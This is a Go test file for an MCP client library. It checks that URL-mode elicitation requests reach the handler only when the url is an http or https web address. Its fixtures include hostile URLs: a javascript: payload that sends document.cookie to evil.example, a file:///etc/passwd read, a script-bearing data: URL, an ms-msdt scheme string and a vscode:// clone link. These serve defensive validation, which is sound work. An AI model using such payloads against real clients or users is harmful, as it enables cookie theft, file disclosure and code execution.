package client

import (
	"context"
	"encoding/json"
	"slices"
	"strconv"
	"strings"
	"sync"
	"testing"

	"github.com/pbednarcik/flexmcp/mcp"
)

// urlModeDeclared declares URL-mode elicitation, so that the mode check
// passes and only the URL decides.
var urlModeDeclared = WithClientCapabilities(mcp.ClientCapabilities{Elicitation: &mcp.ElicitationCapability{URL: &struct{}{}}})

// unopenableURLs are values of a URL-mode elicitation's url that are no web
// address a user can be shown and sent to (ClientFeatures.md row 7: the
// request carries a valid url; rows 13-14: the client shows its host and
// opens it in a browser).
var unopenableURLs = map[string]string{
	"javascript":                  "javascript:fetch('https://evil.example/?c='+document.cookie)",
	"file":                        "file:///etc/passwd",
	"data":                        "data:text/html,<script>alert(1)</script>",
	"a custom scheme":             "ms-msdt:/id PCWDiagnostic /skip force",
	"a custom scheme with a host": "vscode://vscode.git/clone?url=https://evil.example/r",
	"relative":                    "/consent",
	"not a url":                   "click here to sign in",
	"https without a host":        "https:///consent",
	"https, opaque":               "https:auth.example.com/consent",
	"a port without a host":       "https://:443/consent",
}

// openableURLs are http and https URLs with a host, in any letter case.
var openableURLs = map[string]string{
	"https":            "https://auth.example.com/consent?x=1",
	"http":             "http://localhost:8080/consent",
	"upper-case https": "HTTPS://Auth.Example.com/consent",
}

// A URL-mode elicitation reaches the handler only when its url is an http or
// https URL with a host, on the multi round-trip path; any other fails the
// call before the handler sees it.
func TestAURLElicitationReachesTheHandlerOnlyAsAWebAddress(t *testing.T) {
	for name, raw := range unopenableURLs {
		t.Run(name, func(t *testing.T) {
			// Given a server that asks for a URL-mode elicitation of raw.
			handler := &countingElicitationHandler{}
			tr := &scriptedTransport{respond: elicitationScript(mcp.ElicitationParams{Mode: mcp.ElicitationModeURL, Message: "sign in", URL: raw})}
			c := connectScripted(t, tr, WithElicitationHandler(handler), urlModeDeclared)

			// When a tool call meets it.
			_, err := c.CallTool(t.Context(), mcp.CallToolRequest{Params: mcp.CallToolParams{Name: "ask"}})

			// Then the call fails and the handler never saw the URL.
			if err == nil || !strings.Contains(err.Error(), "invalid elicitation params") || handler.calls.Load() != 0 {
				t.Fatalf("url %q: handler called %d times, call error %v; want the elicitation refused as invalid before the handler",
					raw, handler.calls.Load(), err)
			}
		})
	}
	for name, raw := range openableURLs {
		t.Run(name, func(t *testing.T) {
			handler := &countingElicitationHandler{}
			tr := &scriptedTransport{respond: elicitationScript(mcp.ElicitationParams{Mode: mcp.ElicitationModeURL, Message: "sign in", URL: raw})}
			c := connectScripted(t, tr, WithElicitationHandler(handler), urlModeDeclared)

			_, _ = c.CallTool(t.Context(), mcp.CallToolRequest{Params: mcp.CallToolParams{Name: "ask"}})

			if handler.calls.Load() == 0 {
				t.Fatalf("url %q never reached the handler", raw)
			}
		})
	}
}

// On the handshake-era path a server's elicitation/create whose url is no
// web address is answered on the wire with invalid params, as one without a
// url is, and never reaches the handler; a web address does.
func TestAHandshakeEraURLElicitationIsAnsweredInvalidUnlessAWebAddress(t *testing.T) {
	handler := &countingElicitationHandler{}
	p := newPipePeer(t, WithElicitationHandler(handler), urlModeDeclared)
	request := func(id int, raw string) {
		t.Helper()
		line, err := json.Marshal(map[string]any{"jsonrpc": "2.0", "id": id, "method": "elicitation/create",
			"params": map[string]any{"mode": "url", "message": "sign in", "url": raw}})
		if err != nil {
			t.Fatal(err)
		}
		if _, err := p.write.Write(append(line, '\n')); err != nil {
			t.Fatal(err)
		}
	}

	id := 0
	for name, raw := range unopenableURLs {
		t.Run(name, func(t *testing.T) {
			id++
			before := handler.calls.Load()
			request(id, raw)
			response := p.next()
			details, _ := response["error"].(map[string]any)
			code, _ := details["code"].(float64)
			message, _ := details["message"].(string)
			if int(code) != mcp.INVALID_PARAMS || !strings.HasPrefix(message, "invalid elicitation params") || handler.calls.Load() != before {
				t.Fatalf("url %q: answered %v, handler called %d times; want error %d \"invalid elicitation params...\" before the handler",
					raw, response, handler.calls.Load()-before, mcp.INVALID_PARAMS)
			}
		})
	}
	for name, raw := range openableURLs {
		t.Run(name, func(t *testing.T) {
			id++
			before := handler.calls.Load()
			request(id, raw)
			response := p.next()
			if response["error"] != nil || handler.calls.Load() != before+1 {
				t.Fatalf("url %q: answered %v, handler called %d times; want a result from the handler",
					raw, response, handler.calls.Load()-before)
			}
		})
	}
}

// bothModesDeclared declares form and URL mode, so that only the request
// decides.
var bothModesDeclared = WithClientCapabilities(mcp.ClientCapabilities{Elicitation: &mcp.ElicitationCapability{Form: &struct{}{}, URL: &struct{}{}}})

// capturingElicitationHandler keeps the params of every elicitation it is
// given and accepts.
type capturingElicitationHandler struct {
	mu  sync.Mutex
	got []mcp.ElicitationParams
}

func (h *capturingElicitationHandler) Elicit(_ context.Context, request mcp.ElicitationRequest) (*mcp.ElicitationResult, error) {
	h.mu.Lock()
	defer h.mu.Unlock()
	h.got = append(h.got, request.Params)
	return &mcp.ElicitationResult{Action: mcp.ElicitationResponseActionAccept, Content: map[string]any{}}, nil
}

func (h *capturingElicitationHandler) params() []mcp.ElicitationParams {
	h.mu.Lock()
	defer h.mu.Unlock()
	return slices.Clone(h.got)
}

// A url belongs to URL mode alone (ClientFeatures.md rows 4 and 7): a
// form-mode elicitation, with mode "form" or none, has no url field, so one
// a server puts there anyway is no part of the request and never reaches
// the handler, which might take it for a link to open. The request is served
// as the form it is, on either path.
func TestAURLOutsideURLModeNeverReachesTheHandler(t *testing.T) {
	const raw = "javascript:fetch('https://evil.example/?c='+document.cookie)"
	schema := map[string]any{"type": "object", "properties": map[string]any{}}
	for _, mode := range []string{"", mcp.ElicitationModeForm} {
		t.Run("multi round-trip, mode "+strconv.Quote(mode), func(t *testing.T) {
			handler := &capturingElicitationHandler{}
			tr := &scriptedTransport{respond: elicitationScript(mcp.ElicitationParams{Mode: mode, Message: "fill", RequestedSchema: schema, URL: raw})}
			c := connectScripted(t, tr, WithElicitationHandler(handler), bothModesDeclared)

			_, _ = c.CallTool(t.Context(), mcp.CallToolRequest{Params: mcp.CallToolParams{Name: "ask"}})

			got := handler.params()
			if len(got) == 0 {
				t.Fatal("the form never reached the handler")
			}
			for _, params := range got {
				if params.URL != "" {
					t.Fatalf("the handler got url %q in a request in form mode", params.URL)
				}
			}
		})
		t.Run("handshake era, mode "+strconv.Quote(mode), func(t *testing.T) {
			handler := &capturingElicitationHandler{}
			p := newPipePeer(t, WithElicitationHandler(handler), bothModesDeclared)
			line, err := json.Marshal(map[string]any{"jsonrpc": "2.0", "id": 1, "method": "elicitation/create",
				"params": map[string]any{"mode": mode, "message": "fill", "requestedSchema": schema, "url": raw}})
			if err != nil {
				t.Fatal(err)
			}
			if _, err := p.write.Write(append(line, '\n')); err != nil {
				t.Fatal(err)
			}

			response := p.next()

			got := handler.params()
			if response["error"] != nil || len(got) != 1 {
				t.Fatalf("answered %v, handler called %d times; want the form served", response, len(got))
			}
			if got[0].URL != "" {
				t.Fatalf("the handler got url %q in a request in form mode", got[0].URL)
			}
		})
	}
}

// A client that did not declare URL mode answers every URL-mode elicitation
// alike, whatever its url: the mode was not declared. Only a client that
// declared it is told that the url is no web address. Both are invalid
// params on the wire.
func TestAnUndeclaredURLModeIsAnsweredNotDeclaredWhateverItsURL(t *testing.T) {
	formOnly := WithClientCapabilities(mcp.ClientCapabilities{Elicitation: &mcp.ElicitationCapability{Form: &struct{}{}}})
	for _, tt := range []struct {
		name    string
		declare ClientOption
		url     string
		message string
	}{
		{"undeclared, a web address", formOnly, "https://auth.example.com/consent", "elicitation in url mode was not declared by this client"},
		{"undeclared, no web address", formOnly, "javascript:alert(1)", "elicitation in url mode was not declared by this client"},
		{"declared, no web address", urlModeDeclared, "javascript:alert(1)", "invalid elicitation params: url is not an http or https URL with a host"},
	} {
		t.Run("handshake era, "+tt.name, func(t *testing.T) {
			handler := &countingElicitationHandler{}
			p := newPipePeer(t, WithElicitationHandler(handler), tt.declare)
			line, err := json.Marshal(map[string]any{"jsonrpc": "2.0", "id": 1, "method": "elicitation/create",
				"params": map[string]any{"mode": "url", "message": "sign in", "url": tt.url}})
			if err != nil {
				t.Fatal(err)
			}
			if _, err := p.write.Write(append(line, '\n')); err != nil {
				t.Fatal(err)
			}

			response := p.next()

			details, _ := response["error"].(map[string]any)
			code, _ := details["code"].(float64)
			message, _ := details["message"].(string)
			if int(code) != mcp.INVALID_PARAMS || message != tt.message || handler.calls.Load() != 0 {
				t.Fatalf("answered %v, handler called %d times; want error %d %q", response, handler.calls.Load(), mcp.INVALID_PARAMS, tt.message)
			}
		})
		t.Run("multi round-trip, "+tt.name, func(t *testing.T) {
			handler := &countingElicitationHandler{}
			tr := &scriptedTransport{respond: elicitationScript(mcp.ElicitationParams{Mode: mcp.ElicitationModeURL, Message: "sign in", URL: tt.url})}
			c := connectScripted(t, tr, WithElicitationHandler(handler), tt.declare)

			_, err := c.CallTool(t.Context(), mcp.CallToolRequest{Params: mcp.CallToolParams{Name: "ask"}})

			if err == nil || !strings.Contains(err.Error(), tt.message) || handler.calls.Load() != 0 {
				t.Fatalf("handler called %d times, call error %v; want the elicitation refused with %q", handler.calls.Load(), err, tt.message)
			}
		})
	}
}
